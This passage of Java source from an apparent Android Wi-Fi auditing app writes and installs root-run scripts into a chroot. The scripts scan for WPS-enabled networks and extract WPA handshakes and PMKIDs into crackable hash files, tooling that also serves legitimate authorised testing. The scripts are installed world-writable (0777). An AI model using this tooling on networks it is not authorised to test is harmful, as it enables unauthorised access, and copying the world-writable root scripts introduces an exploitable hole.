            writer.write(buildSyncScriptContent(appMirrorPath));
            script.setReadable(true, false);
            script.setWritable(true, false);
            script.setExecutable(true, false);
            return true;
        } catch (IOException exception) {
            return false;
        } finally {
            if (writer != null) {
                try {
                    writer.close();
                } catch (IOException ignored) {
                }
            }
        }
    }

    private boolean writeSharedLiveCaptureScript() {
        File sharedDir = getSharedWaveTracerDir();
        if (sharedDir == null) {
            return false;
        }
        File script = new File(sharedDir, "live_capture.py");
        FileWriter writer = null;
        try {
            writer = new FileWriter(script, false);
            writer.write(buildLiveCaptureScriptContent());
            script.setReadable(true, false);
            script.setWritable(true, false);
            script.setExecutable(true, false);
            return true;
        } catch (IOException exception) {
            return false;
        } finally {
            if (writer != null) {
                try {
                    writer.close();
                } catch (IOException ignored) {
                }
            }
        }
    }

    private boolean writeSharedWpsScanScript() {
        File sharedDir = getSharedWaveTracerDir();
        if (sharedDir == null) {
            return false;
        }
        File script = new File(sharedDir, "wps_scan.py");
        FileWriter writer = null;
        try {
            writer = new FileWriter(script, false);
            writer.write(buildWpsScanScriptContent());
            script.setReadable(true, false);
            script.setWritable(true, false);
            script.setExecutable(true, false);
            return true;
        } catch (IOException exception) {
            return false;
        } finally {
            if (writer != null) {
                try {
                    writer.close();
                } catch (IOException ignored) {
                }
            }
        }
    }

    private boolean installSyncScriptIntoChroot() {
        File sharedDir = getSharedWaveTracerDir();
        if (sharedDir == null) {
            return false;
        }
        File script = new File(sharedDir, "sync.sh");
        if (!script.exists()) {
            return false;
        }
        String hostRoot = CHROOT_ROOT;
        String hostRootDir = hostRoot + WAVETRACER_ROOT;
        String source = script.getAbsolutePath();
        String target = hostRoot + SYNC_SCRIPT;
        String command = joinShellCommands(
                "mkdir -p " + shellQuote(hostRootDir) + " " + shellQuote(hostRoot + TMP_DIR) + " " + shellQuote(hostRoot + CAPTURE_DIR),
                "cat " + shellQuote(source) + " > " + shellQuote(target),
                "chmod 0777 " + shellQuote(target));
        int mountMasterExitCode = runSuCommand(new String[] {"su", "-mm", "-c", command});
        if (mountMasterExitCode == 0) {
            return true;
        }
        return runSuCommand(new String[] {"su", "-c", command}) == 0;
    }

    private boolean installLiveCaptureScriptIntoChroot() {
        File sharedDir = getSharedWaveTracerDir();
        if (sharedDir == null) {
            return false;
        }
        File script = new File(sharedDir, "live_capture.py");
        if (!script.exists()) {
            return false;
        }
        String source = script.getAbsolutePath();
        String target = CHROOT_ROOT + LIVE_CAPTURE_SCRIPT;
        String command = joinShellCommands(
                "mkdir -p " + shellQuote(CHROOT_ROOT + WAVETRACER_ROOT) + " " + shellQuote(CHROOT_ROOT + STATE_DIR),
                "cat " + shellQuote(source) + " > " + shellQuote(target),
                "chmod 0777 " + shellQuote(target));
        int mountMasterExitCode = runSuCommand(new String[] {"su", "-mm", "-c", command});
        if (mountMasterExitCode == 0) {
            return true;
        }
        return runSuCommand(new String[] {"su", "-c", command}) == 0;
    }

    private boolean installWpsScanScriptIntoChroot() {
        File sharedDir = getSharedWaveTracerDir();
        if (sharedDir == null) {
            return false;
        }
        File script = new File(sharedDir, "wps_scan.py");
        if (!script.exists()) {
            return false;
        }
        String source = script.getAbsolutePath();
        String target = CHROOT_ROOT + WPS_SCAN_SCRIPT;
        String command = joinShellCommands(
                "mkdir -p " + shellQuote(CHROOT_ROOT + WAVETRACER_ROOT) + " " + shellQuote(CHROOT_ROOT + STATE_DIR),
                "cat " + shellQuote(source) + " > " + shellQuote(target),
                "chmod 0777 " + shellQuote(target));
        int mountMasterExitCode = runSuCommand(new String[] {"su", "-mm", "-c", command});
        if (mountMasterExitCode == 0) {
            return true;
        }
        return runSuCommand(new String[] {"su", "-c", command}) == 0;
    }

    private int runSuCommand(String[] args) {
        Process process = null;
        BufferedReader reader = null;
        try {
            process = new ProcessBuilder(args)
                    .redirectErrorStream(true)
                    .start();
            reader = new BufferedReader(new java.io.InputStreamReader(process.getInputStream()));
            while (reader.readLine() != null) {
                // Drain output so su cannot block.
            }
            return process.waitFor();
        } catch (Exception exception) {
            return -1;
        } finally {
            if (reader != null) {
                try {
                    reader.close();
                } catch (IOException ignored) {
                }
            }
            if (process != null) {
                process.destroy();
            }
        }
    }

    private CommandResult runRootCommandCapture(String command, int timeoutSeconds) {
        final StringBuilder output = new StringBuilder();
        Process process = null;
        Thread readerThread = null;
        try {
            process = new ProcessBuilder("su", "-c", command)
                    .redirectErrorStream(true)
                    .start();
            final Process running = process;
            readerThread = new Thread(new Runnable() {
                @Override
                public void run() {
                    BufferedReader reader = null;
                    try {
                        reader = new BufferedReader(new InputStreamReader(running.getInputStream()));
                        String line;
                        while ((line = reader.readLine()) != null) {
                            output.append(line).append('\n');
                        }
                    } catch (IOException ignored) {
                    } finally {
                        if (reader != null) {
                            try {
                                reader.close();
                            } catch (IOException ignored) {
                            }
                        }
                    }
                }
            });
            readerThread.start();
            long deadline = System.currentTimeMillis() + Math.max(1, timeoutSeconds) * 1000L;
            while (true) {
                try {
                    int exitCode = process.exitValue();
                    try {
                        readerThread.join(1000);
                    } catch (InterruptedException ignored) {
                    }
                    return new CommandResult(exitCode, output.toString());
                } catch (IllegalThreadStateException stillRunning) {
                    if (System.currentTimeMillis() > deadline) {
                        process.destroy();
                        return new CommandResult(124, output.toString() + "\nTimeout");
                    }
                    try {
                        Thread.sleep(120);
                    } catch (InterruptedException interrupted) {
                        process.destroy();
                        Thread.currentThread().interrupt();
                        return new CommandResult(130, output.toString());
                    }
                }
            }
        } catch (Exception exception) {
            return new CommandResult(-1, exception.getMessage() == null ? "" : exception.getMessage());
        } finally {
            if (process != null) {
                process.destroy();
            }
        }
    }

    private File ensureBundledTool(String assetName) {
        File binDir = new File(getFilesDir(), "bin");
        if (!binDir.exists() && !binDir.mkdirs()) {
            return null;
        }
        File target = new File(binDir, assetName);
        InputStream input = null;
        OutputStream output = null;
        try {
            input = getAssets().open(assetName);
            output = new FileOutputStream(target, false);
            copyStream(input, output);
            target.setReadable(true, false);
            target.setWritable(true, true);
            target.setExecutable(true, false);
            runRootCommandCapture("chmod 755 " + shellQuote(target.getAbsolutePath()), 5);
            return target;
        } catch (IOException exception) {
            return null;
        } finally {
            closeQuietly(input);
            closeQuietly(output);
        }
    }

    private String buildSyncScriptContent(String appMirrorPath) {
        StringBuilder script = new StringBuilder();
        appendSyncShell(script, appMirrorPath);
        return script.toString();
    }

    private String buildWpsScanScriptContent() {
        StringBuilder script = new StringBuilder();
        commandLine(script, "#!/usr/bin/env python3");
        commandLine(script, "import csv");
        commandLine(script, "import os");
        commandLine(script, "import re");
        commandLine(script, "import shutil");
        commandLine(script, "import subprocess");
        commandLine(script, "import time");
        commandLine(script, "");
        commandLine(script, "IFACE = os.environ.get('WT_WPS_IFACE', 'wlan0')");
        commandLine(script, "STATE = os.environ.get('WT_WPS_STATE', '/wavetracer/state')");
        commandLine(script, "MIRROR = os.environ.get('WT_WPS_MIRROR', '')");
        commandLine(script, "OUT = os.path.join(STATE, 'wps_scan.csv')");
        commandLine(script, "OUI = {");
        commandLine(script, "    '001018': 'Broadcom', '001A2B': 'Atheros', '0024D7': 'Intel', '2CB6C2': 'TP-Link',");
        commandLine(script, "    '34F64B': 'Xiaomi', '36F647': 'Xiaomi', '44FB5A': 'Digi', '5078B3': 'Arcadyan',");
        commandLine(script, "    '58B568': 'Sagemcom', '6475DA': 'Sagemcom', '807871': 'Sagemcom', '8CFDDE': 'Sagemcom',");
        commandLine(script, "    'A02D13': 'Vodafone', 'CCD4A1': 'MitraStar', 'DC5193': 'Digi', 'E4AB89': 'MitraStar'");
        commandLine(script, "}");
        commandLine(script, "");
        commandLine(script, "def ensure_dir(path):");
        commandLine(script, "    if path:");
        commandLine(script, "        os.makedirs(path, exist_ok=True)");
        commandLine(script, "");
        commandLine(script, "def normalize_mac(value):");
        commandLine(script, "    return re.sub(r'[^0-9A-Fa-f]', '', value or '').upper()");
        commandLine(script, "");
        commandLine(script, "def oui_vendor(mac):");
        commandLine(script, "    key = normalize_mac(mac)[:6]");
        commandLine(script, "    return OUI.get(key, 'OUI ' + key if key else 'NA')");
        commandLine(script, "");
        commandLine(script, "def channel_from_freq(freq_text):");
        commandLine(script, "    try:");
        commandLine(script, "        freq = int(float(freq_text))");
        commandLine(script, "    except Exception:");
        commandLine(script, "        return 'NA'");
        commandLine(script, "    if freq == 2484:");
        commandLine(script, "        return '14'");
        commandLine(script, "    if 2412 <= freq <= 2472:");
        commandLine(script, "        return str((freq - 2407) // 5)");
        commandLine(script, "    if 4910 <= freq <= 4980:");
        commandLine(script, "        return str((freq - 4000) // 5)");
        commandLine(script, "    if 5000 <= freq <= 5900:");
        commandLine(script, "        return str((freq - 5000) // 5)");
        commandLine(script, "    return 'NA'");
        commandLine(script, "");
        commandLine(script, "def write_records(records, error=''):");
        commandLine(script, "    ensure_dir(STATE)");
        commandLine(script, "    with open(OUT, 'w', encoding='utf-8', newline='') as handle:");
        commandLine(script, "        writer = csv.writer(handle)");
        commandLine(script, "        writer.writerow(['essid', 'bssid', 'signal', 'channel', 'wps_version', 'manufacturer', 'seen_at'])");
        commandLine(script, "        for item in records:");
        commandLine(script, "            writer.writerow([item.get('essid', ''), item.get('bssid', ''), item.get('signal', 'NA'), item.get('channel', 'NA'), item.get('wps_version', ''), item.get('manufacturer', 'NA'), item.get('seen_at', '')])");
        commandLine(script, "    if MIRROR:");
        commandLine(script, "        ensure_dir(MIRROR)");
        commandLine(script, "        shutil.copy2(OUT, os.path.join(MIRROR, 'wps_scan.csv'))");
        commandLine(script, "    if error:");
        commandLine(script, "        print(error)");
        commandLine(script, "    print('WPS networks: {}'.format(len(records)))");
        commandLine(script, "");
        commandLine(script, "def flush(records, item):");
        commandLine(script, "    if not item or not item.get('bssid'):");
        commandLine(script, "        return");
        commandLine(script, "    item['manufacturer'] = item.get('manufacturer') or oui_vendor(item.get('bssid', ''))");
        commandLine(script, "    item['wps_version'] = item.get('wps_version', '')");
        commandLine(script, "    records.append(item)");
        commandLine(script, "");
        commandLine(script, "ensure_dir(STATE)");
        commandLine(script, "print('WaveTracer WPS scan on {}'.format(IFACE))");
        commandLine(script, "try:");
        commandLine(script, "    output = subprocess.check_output(['iw', 'dev', IFACE, 'scan'], stderr=subprocess.STDOUT, text=True, errors='replace', timeout=50)");
        commandLine(script, "except Exception as exc:");
        commandLine(script, "    write_records([], 'WPS scan error: {}'.format(exc))");
        commandLine(script, "    raise SystemExit(1)");
        commandLine(script, "");
        commandLine(script, "records = []");
        commandLine(script, "current = None");
        commandLine(script, "in_wps = False");
        commandLine(script, "now = time.strftime('%Y-%m-%d %H:%M:%S', time.localtime())");
        commandLine(script, "for raw in output.splitlines():");
        commandLine(script, "    line = raw.strip()");
        commandLine(script, "    if line.startswith('BSS '):");
        commandLine(script, "        flush(records, current)");
        commandLine(script, "        mac = line.split()[1].split('(')[0]");
        commandLine(script, "        current = {'bssid': mac.lower(), 'essid': '', 'signal': 'NA', 'channel': 'NA', 'seen_at': now}");
        commandLine(script, "        in_wps = False");
        commandLine(script, "        continue");
        commandLine(script, "    if current is None:");
        commandLine(script, "        continue");
        commandLine(script, "    if line.startswith('SSID:'):");
        commandLine(script, "        current['essid'] = line[5:].strip()");
        commandLine(script, "    elif line.startswith('signal:'):");
        commandLine(script, "        match = re.search(r'(-?\\d+(?:\\.\\d+)?)', line)");
        commandLine(script, "        if match:");
        commandLine(script, "            current['signal'] = match.group(1)");
        commandLine(script, "    elif line.startswith('freq:'):");
        commandLine(script, "        current['channel'] = channel_from_freq(line.split(':', 1)[1].strip())");
        commandLine(script, "    elif line.startswith('DS Parameter set:') and 'channel' in line:");
        commandLine(script, "        match = re.search(r'channel\\s+(\\d+)', line)");
        commandLine(script, "        if match:");
        commandLine(script, "            current['channel'] = match.group(1)");
        commandLine(script, "    elif line.startswith('WPS:'):");
        commandLine(script, "        in_wps = True");
        commandLine(script, "        current.setdefault('wps_version', 'unknown')");
        commandLine(script, "    elif in_wps and 'Version:' in line:");
        commandLine(script, "        match = re.search(r'Version:\\s*([0-9.]+)', line)");
        commandLine(script, "        if match:");
        commandLine(script, "            current['wps_version'] = match.group(1)");
        commandLine(script, "    elif in_wps and 'Manufacturer:' in line:");
        commandLine(script, "        current['manufacturer'] = line.split('Manufacturer:', 1)[1].strip()");
        commandLine(script, "flush(records, current)");
        commandLine(script, "write_records(records)");
        return script.toString();
    }

    private String buildLiveCaptureScriptContent() {
        StringBuilder script = new StringBuilder();
        commandLine(script, "#!/usr/bin/env python3");
        commandLine(script, "import csv");
        commandLine(script, "import fcntl");
        commandLine(script, "import os");
        commandLine(script, "import pty");
        commandLine(script, "import re");
        commandLine(script, "import select");
        commandLine(script, "import shutil");
        commandLine(script, "import struct");
        commandLine(script, "import subprocess");
        commandLine(script, "import sys");
        commandLine(script, "import termios");
        commandLine(script, "import time");
        commandLine(script, "");
        commandLine(script, "STATE = os.environ.get('WT_STATE', '/wavetracer/state')");
        commandLine(script, "MIRROR = os.environ.get('WT_MIRROR', '')");
        commandLine(script, "SESSION = os.environ.get('WT_SESSION', '')");
        commandLine(script, "PCAPNG = os.environ.get('WT_PCAPNG', os.path.join(SESSION, 'capture.pcapng') if SESSION else '')");
        commandLine(script, "CAPTURE_CSV = os.environ.get('WT_CAPTURE_CSV', os.path.splitext(PCAPNG)[0] + '.csv' if PCAPNG else '')");
        commandLine(script, "LIVE_HASH = os.path.join(STATE, 'live.22000')");
        commandLine(script, "LIVE_AP_CSV = os.path.join(STATE, 'live_hcx.csv')");
        commandLine(script, "STATUS = os.path.join(STATE, 'status.properties')");
        commandLine(script, "LIVE = os.path.join(STATE, 'live.csv')");
        commandLine(script, "ANSI = re.compile(r'\\x1b\\[[0-9;?]*[A-Za-z]')");
        commandLine(script, "HEADER = re.compile(r'LAST\\s+(.+?)\\s+MAC-AP')");
        commandLine(script, "ROW = re.compile(r'^\\s*(\\d{1,3})\\s+(\\d{2}:\\d{2}:\\d{2})(.*?)([0-9a-fA-F]{12})(?:\\s+(.*))?$')");
        commandLine(script, "records = {}");
        commandLine(script, "line_buffer = ''");
        commandLine(script, "slot_names = ['R', '1', '3', 'P', 'S']");
        commandLine(script, "last_csv_scan = 0");
        commandLine(script, "last_hash_scan = 0");
        commandLine(script, "hcx_all_supported = None");
        commandLine(script, "");
        commandLine(script, "def ensure_dir(path):");
        commandLine(script, "    if path:");
        commandLine(script, "        os.makedirs(path, exist_ok=True)");
        commandLine(script, "");
        commandLine(script, "def mirror_file(path):");
        commandLine(script, "    if not MIRROR or not os.path.exists(path):");
        commandLine(script, "        return");
        commandLine(script, "    try:");
        commandLine(script, "        ensure_dir(MIRROR)");
        commandLine(script, "        shutil.copy2(path, os.path.join(MIRROR, os.path.basename(path)))");
        commandLine(script, "        os.chmod(os.path.join(MIRROR, os.path.basename(path)), 0o666)");
        commandLine(script, "    except Exception:");
        commandLine(script, "        pass");
        commandLine(script, "");
        commandLine(script, "def now_text():");
        commandLine(script, "    return time.strftime('%Y-%m-%d %H:%M:%S', time.localtime())");
        commandLine(script, "");
        commandLine(script, "def write_status(running):");
        commandLine(script, "    ensure_dir(STATE)");
        commandLine(script, "    with open(STATUS, 'w', encoding='utf-8') as handle:");
        commandLine(script, "        handle.write('running={}\\n'.format(1 if running else 0))");
        commandLine(script, "        handle.write('session={}\\n'.format(SESSION))");
        commandLine(script, "        handle.write('updated={}\\n'.format(int(time.time())))");
        commandLine(script, "        handle.write('updated_text={}\\n'.format(now_text()))");
        commandLine(script, "    mirror_file(STATUS)");
        commandLine(script, "");
        commandLine(script, "def normalize_mac(value):");
        commandLine(script, "    return re.sub(r'[^0-9a-f]', '', (value or '').lower())");
        commandLine(script, "");
        commandLine(script, "def decode_hex(value):");
        commandLine(script, "    try:");
        commandLine(script, "        return bytes.fromhex(value or '').decode('utf-8', errors='replace')");
        commandLine(script, "    except Exception:");
        commandLine(script, "        return value or ''");
        commandLine(script, "");
        commandLine(script, "def hcx_supports_all(hcx):");
        commandLine(script, "    global hcx_all_supported");
        commandLine(script, "    if hcx_all_supported is not None:");
        commandLine(script, "        return hcx_all_supported");
        commandLine(script, "    try:");
        commandLine(script, "        help_text = subprocess.check_output([hcx, '-h'], stderr=subprocess.STDOUT, text=True, errors='ignore', timeout=3)");
        commandLine(script, "        hcx_all_supported = '--all' in help_text");
        commandLine(script, "    except Exception:");
        commandLine(script, "        hcx_all_supported = False");
        commandLine(script, "    return hcx_all_supported");
        commandLine(script, "");
        commandLine(script, "def find_tool(name):");
        commandLine(script, "    found = shutil.which(name)");
        commandLine(script, "    if found:");
        commandLine(script, "        return found");
        commandLine(script, "    for prefix in ['/usr/bin', '/usr/sbin', '/usr/local/bin', '/usr/local/sbin', '/bin', '/sbin']:");
        commandLine(script, "        path = os.path.join(prefix, name)");
        commandLine(script, "        if os.path.exists(path) and os.access(path, os.X_OK):");
        commandLine(script, "            return path");
        commandLine(script, "    return None");
        commandLine(script, "");
        commandLine(script, "def parse_slots(area):");
        commandLine(script, "    count = max(1, len(slot_names))");
        commandLine(script, "    slots_best = [False] * count");
        commandLine(script, "    score_best = -1");
        commandLine(script, "    source = ''.join('+' if char == '+' else ' ' for char in area)");
        commandLine(script, "    limit = max(1, len(source) - ((count - 1) * 2))");
        commandLine(script, "    for offset in range(0, limit):");
        commandLine(script, "        slots = []");
        commandLine(script, "        for index in range(count):");
        commandLine(script, "            pos = offset + index * 2");
        commandLine(script, "            slots.append(pos < len(source) and source[pos] == '+')");
        commandLine(script, "        score = sum(1 for item in slots if item)");
        commandLine(script, "        if score > score_best:");
        commandLine(script, "            score_best = score");
        commandLine(script, "            slots_best = slots");
        commandLine(script, "    return slots_best");
        commandLine(script, "");
        commandLine(script, "def flags_text(slots):");
        commandLine(script, "    return ''.join(slot_names[i] if i < len(slots) and slots[i] else '-' for i in range(len(slot_names)))");
        commandLine(script, "");
        commandLine(script, "def slot_map(slots):");
        commandLine(script, "    return {slot_names[i]: (i < len(slots) and slots[i]) for i in range(len(slot_names))}");
        commandLine(script, "");
        commandLine(script, "def update_header(line):");
        commandLine(script, "    global slot_names");
        commandLine(script, "    match = HEADER.search(line)");
        commandLine(script, "    if not match:");
        commandLine(script, "        return");
        commandLine(script, "    names = re.findall(r'[A-Za-z0-9]+', match.group(1))");
        commandLine(script, "    if names:");
        commandLine(script, "        slot_names = names");
        commandLine(script, "");
        commandLine(script, "def write_live():");
        commandLine(script, "    ensure_dir(STATE)");
        commandLine(script, "    rows = sorted(records.values(), key=lambda item: item.get('seen_order', 0), reverse=True)");
        commandLine(script, "    with open(LIVE, 'w', encoding='utf-8', newline='') as handle:");
        commandLine(script, "        writer = csv.writer(handle)");
        commandLine(script, "        writer.writerow(['bssid', 'essid', 'channel', 'last_seen', 'handshake', 'pmkid', 'flags'])");
        commandLine(script, "        for item in rows:");
        commandLine(script, "            writer.writerow([item.get('bssid', ''), item.get('essid', ''), item.get('channel', ''), item.get('last_seen', ''), 1 if item.get('handshake') else 0, 1 if item.get('pmkid') else 0, item.get('flags', '')])");
        commandLine(script, "    mirror_file(LIVE)");
        commandLine(script, "    write_status(True)");
        commandLine(script, "");
        commandLine(script, "def upsert_network(bssid, essid, channel, last_seen, handshake=False, pmkid=False, flags=''):");
        commandLine(script, "    bssid = normalize_mac(bssid)");
        commandLine(script, "    if len(bssid) != 12:");
        commandLine(script, "        return False");
        commandLine(script, "    key = bssid");
        commandLine(script, "    item = records.get(key)");
        commandLine(script, "    essid_clean = (essid or '').strip()");
        commandLine(script, "    if item is None and essid_clean:");
        commandLine(script, "        for existing_key, existing in list(records.items()):");
        commandLine(script, "            if existing.get('essid') == essid_clean:");
        commandLine(script, "                item = existing");
        commandLine(script, "                if (channel or last_seen) and existing_key != bssid:");
        commandLine(script, "                    del records[existing_key]");
        commandLine(script, "                    key = bssid");
        commandLine(script, "                    item['bssid'] = bssid");
        commandLine(script, "                else:");
        commandLine(script, "                    key = existing_key");
        commandLine(script, "                break");
        commandLine(script, "    if item is None:");
        commandLine(script, "        item = {'bssid': bssid, 'seen_order': 0}");
        commandLine(script, "    if essid:");
        commandLine(script, "        item['essid'] = essid_clean");
        commandLine(script, "    elif not item.get('essid'):");
        commandLine(script, "        item['essid'] = 'hidden_' + bssid");
        commandLine(script, "    if channel:");
        commandLine(script, "        item['channel'] = str(channel).strip()");
        commandLine(script, "    if last_seen:");
        commandLine(script, "        item['last_seen'] = str(last_seen).strip()");
        commandLine(script, "    if flags:");
        commandLine(script, "        item['flags'] = flags");
        commandLine(script, "    item['handshake'] = bool(item.get('handshake')) or bool(handshake)");
        commandLine(script, "    item['pmkid'] = bool(item.get('pmkid')) or bool(pmkid)");
        commandLine(script, "    item['seen_order'] = time.time()");
        commandLine(script, "    records[key] = item");
        commandLine(script, "    return True");
        commandLine(script, "");
        commandLine(script, "def update_from_line(line):");
        commandLine(script, "    clean = ANSI.sub('', line).replace('\\r', '').strip()");
        commandLine(script, "    update_header(clean)");
        commandLine(script, "    match = ROW.match(clean)");
        commandLine(script, "    if not match:");
        commandLine(script, "        return");
        commandLine(script, "    channel, last_seen, area, bssid, essid = match.groups()");
        commandLine(script, "    bssid = normalize_mac(bssid)");
        commandLine(script, "    if len(bssid) != 12:");
        commandLine(script, "        return");
        commandLine(script, "    essid = (essid or '').strip()");
        commandLine(script, "    if not essid:");
        commandLine(script, "        essid = 'hidden_' + bssid");
        commandLine(script, "    slots = parse_slots(area or '')");
        commandLine(script, "    mapped = slot_map(slots)");
        commandLine(script, "    changed = upsert_network(bssid, essid, channel, last_seen, bool(mapped.get('2')) or bool(mapped.get('3')) or (bool(mapped.get('1')) and bool(mapped.get('3'))), bool(mapped.get('P')), flags_text(slots))");
        commandLine(script, "    if changed:");
        commandLine(script, "        write_live()");
        commandLine(script, "");
        commandLine(script, "def update_from_hcx_csv_file(path):");
        commandLine(script, "    if not path or not os.path.exists(path):");
        commandLine(script, "        return False");
        commandLine(script, "    changed = False");
        commandLine(script, "    try:");
        commandLine(script, "        with open(path, 'r', encoding='utf-8', errors='replace', newline='') as handle:");
        commandLine(script, "            reader = csv.reader(handle, delimiter='\\t')");
        commandLine(script, "            for row in reader:");
        commandLine(script, "                if len(row) < 9:");
        commandLine(script, "                    continue");
        commandLine(script, "                changed = upsert_network(row[2], row[3], row[8], row[1]) or changed");
        commandLine(script, "    except Exception:");
        commandLine(script, "        return False");
        commandLine(script, "    return changed");
        commandLine(script, "");
        commandLine(script, "def update_from_capture_csv(force=False):");
        commandLine(script, "    global last_csv_scan");
        commandLine(script, "    now = time.time()");
        commandLine(script, "    if not force and now - last_csv_scan < 1:");
        commandLine(script, "        return");
        commandLine(script, "    last_csv_scan = now");
        commandLine(script, "    changed = update_from_hcx_csv_file(CAPTURE_CSV)");
        commandLine(script, "    if changed:");
        commandLine(script, "        write_live()");
        commandLine(script, "");
        commandLine(script, "def update_from_hash_line(line):");
        commandLine(script, "    parts = (line or '').strip().split('*')");
        commandLine(script, "    if len(parts) < 6 or parts[0] != 'WPA':");
        commandLine(script, "        return False");
        commandLine(script, "    hash_type = parts[1]");
        commandLine(script, "    bssid = parts[3]");
        commandLine(script, "    essid = decode_hex(parts[5])");
        commandLine(script, "    return upsert_network(bssid, essid, '', '', handshake=(hash_type == '02'), pmkid=(hash_type == '01'))");
        commandLine(script, "");
        commandLine(script, "def update_from_live_hashes(force=False):");
        commandLine(script, "    global last_hash_scan");
        commandLine(script, "    now = time.time()");
        commandLine(script, "    if not force and now - last_hash_scan < 4:");
        commandLine(script, "        return");
        commandLine(script, "    last_hash_scan = now");
        commandLine(script, "    if not PCAPNG or not os.path.exists(PCAPNG) or os.path.getsize(PCAPNG) < 24:");
        commandLine(script, "        return");
        commandLine(script, "    hcx = find_tool('hcxpcapngtool')");
        commandLine(script, "    if not hcx:");
        commandLine(script, "        return");
        commandLine(script, "    tmp_hash = LIVE_HASH + '.tmp'");
        commandLine(script, "    tmp_csv = LIVE_AP_CSV + '.tmp'");
        commandLine(script, "    cmd = [hcx]");
        commandLine(script, "    if hcx_supports_all(hcx):");
        commandLine(script, "        cmd.append('--all')");
        commandLine(script, "    cmd.extend(['-o', tmp_hash, '--csv=' + tmp_csv, PCAPNG])");
        commandLine(script, "    try:");
        commandLine(script, "        subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=8)");
        commandLine(script, "    except Exception:");
        commandLine(script, "        pass");
        commandLine(script, "    changed = update_from_hcx_csv_file(tmp_csv)");
        commandLine(script, "    try:");
        commandLine(script, "        if os.path.exists(tmp_hash):");
        commandLine(script, "            with open(tmp_hash, 'r', encoding='utf-8', errors='replace') as handle:");
        commandLine(script, "                for line in handle:");
        commandLine(script, "                    changed = update_from_hash_line(line) or changed");
        commandLine(script, "            shutil.move(tmp_hash, LIVE_HASH)");
        commandLine(script, "        if os.path.exists(tmp_csv):");
        commandLine(script, "            shutil.move(tmp_csv, LIVE_AP_CSV)");
        commandLine(script, "    except Exception:");
        commandLine(script, "        pass");
        commandLine(script, "    if changed:");
        commandLine(script, "        write_live()");
        commandLine(script, "");
        commandLine(script, "def periodic_scan(force=False):");
        commandLine(script, "    update_from_capture_csv(force)");
        commandLine(script, "    update_from_live_hashes(force)");
        commandLine(script, "");
        commandLine(script, "def flush_line_buffer():");
        commandLine(script, "    global line_buffer");
        commandLine(script, "    if line_buffer.strip():");
        commandLine(script, "        update_from_line(line_buffer)");
        commandLine(script, "    line_buffer = ''");
        commandLine(script, "");
        commandLine(script, "def feed_text(text):");
        commandLine(script, "    global line_buffer");
        commandLine(script, "    if not text:");
        commandLine(script, "        return");
        commandLine(script, "    sys.stdout.write(text)");
        commandLine(script, "    sys.stdout.flush()");
        commandLine(script, "    parts = text.replace('\\r', '\\n').split('\\n')");
        commandLine(script, "    if line_buffer:");
        commandLine(script, "        parts[0] = line_buffer + parts[0]");
        commandLine(script, "    for part in parts[:-1]:");
        commandLine(script, "        update_from_line(part)");
        commandLine(script, "    line_buffer = parts[-1]");
        commandLine(script, "    if len(line_buffer) > 4096:");
        commandLine(script, "        flush_line_buffer()");
        commandLine(script, "    periodic_scan(False)");
        commandLine(script, "");
        commandLine(script, "def run_stdin():");
        commandLine(script, "    while True:");
        commandLine(script, "        data = os.read(0, 4096)");
        commandLine(script, "        if not data:");
        commandLine(script, "            break");
        commandLine(script, "        feed_text(data.decode('utf-8', errors='replace'))");
        commandLine(script, "    return 0");
        commandLine(script, "");
        commandLine(script, "def run_pty(argv):");
        commandLine(script, "    if not argv:");
        commandLine(script, "        return run_stdin()");
        commandLine(script, "    pid, fd = pty.fork()");
        commandLine(script, "    if pid == 0:");
        commandLine(script, "        try:");
        commandLine(script, "            os.execvp(argv[0], argv)");
        commandLine(script, "        except Exception as exc:");
        commandLine(script, "            os.write(2, ('WaveTracer exec error: {}\\n'.format(exc)).encode('utf-8', errors='replace'))");
        commandLine(script, "            os._exit(127)");
        commandLine(script, "    try:");
        commandLine(script, "        fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack('HHHH', 80, 240, 0, 0))");
        commandLine(script, "    except Exception:");
        commandLine(script, "        pass");
        commandLine(script, "    status = 0");
        commandLine(script, "    try:");
        commandLine(script, "        while True:");
        commandLine(script, "            try:");
        commandLine(script, "                readable, _w, _e = select.select([fd], [], [], 1)");
        commandLine(script, "            except InterruptedError:");
        commandLine(script, "                continue");
        commandLine(script, "            if fd in readable:");
        commandLine(script, "                try:");
        commandLine(script, "                    data = os.read(fd, 4096)");
        commandLine(script, "                except OSError:");
        commandLine(script, "                    break");
        commandLine(script, "                if not data:");
        commandLine(script, "                    break");
        commandLine(script, "                feed_text(data.decode('utf-8', errors='replace'))");
        commandLine(script, "            periodic_scan(False)");
        commandLine(script, "            write_status(True)");
        commandLine(script, "    finally:");
        commandLine(script, "        try:");
        commandLine(script, "            os.close(fd)");
        commandLine(script, "        except OSError:");
        commandLine(script, "            pass");
        commandLine(script, "    try:");
        commandLine(script, "        _pid, status = os.waitpid(pid, 0)");
        commandLine(script, "    except ChildProcessError:");
        commandLine(script, "        return 0");
        commandLine(script, "    if os.WIFEXITED(status):");
        commandLine(script, "        return os.WEXITSTATUS(status)");
        commandLine(script, "    if os.WIFSIGNALED(status):");
        commandLine(script, "        return 128 + os.WTERMSIG(status)");
        commandLine(script, "    return 1");
        commandLine(script, "");
        commandLine(script, "args = sys.argv[1:]");
        commandLine(script, "if args and args[0] == '--':");
        commandLine(script, "    args = args[1:]");
        commandLine(script, "if args and args[0] == '--scan-once':");
        commandLine(script, "    write_status(True)");
        commandLine(script, "    periodic_scan(True)");
        commandLine(script, "    sys.exit(0)");
        commandLine(script, "if args and args[0] == '--watch':");
        commandLine(script, "    write_status(True)");
        commandLine(script, "    try:");
        commandLine(script, "        while True:");
        commandLine(script, "            periodic_scan(False)");
        commandLine(script, "            write_status(True)");
        commandLine(script, "            time.sleep(1)");
        commandLine(script, "    except KeyboardInterrupt:");
        commandLine(script, "        pass");
        commandLine(script, "    sys.exit(0)");
        commandLine(script, "rc = 0");
        commandLine(script, "write_status(True)");
        commandLine(script, "try:");
        commandLine(script, "    rc = run_pty(args) if args else run_stdin()");
        commandLine(script, "finally:");
        commandLine(script, "    flush_line_buffer()");
        commandLine(script, "    periodic_scan(True)");
        commandLine(script, "    write_status(False)");
        commandLine(script, "sys.exit(rc)");
        return script.toString();
    }

    private void appendSyncShell(StringBuilder command, String appMirrorPath) {
        commandLine(command, "#!/bin/sh");
        commandLine(command, "ROOT='/wavetracer'");
        commandLine(command, "TMP=\"$ROOT/tmp\"");
        commandLine(command, "CAP=\"$ROOT/captures\"");
        commandLine(command, "POT=\"$ROOT/hashes.potfile\"");
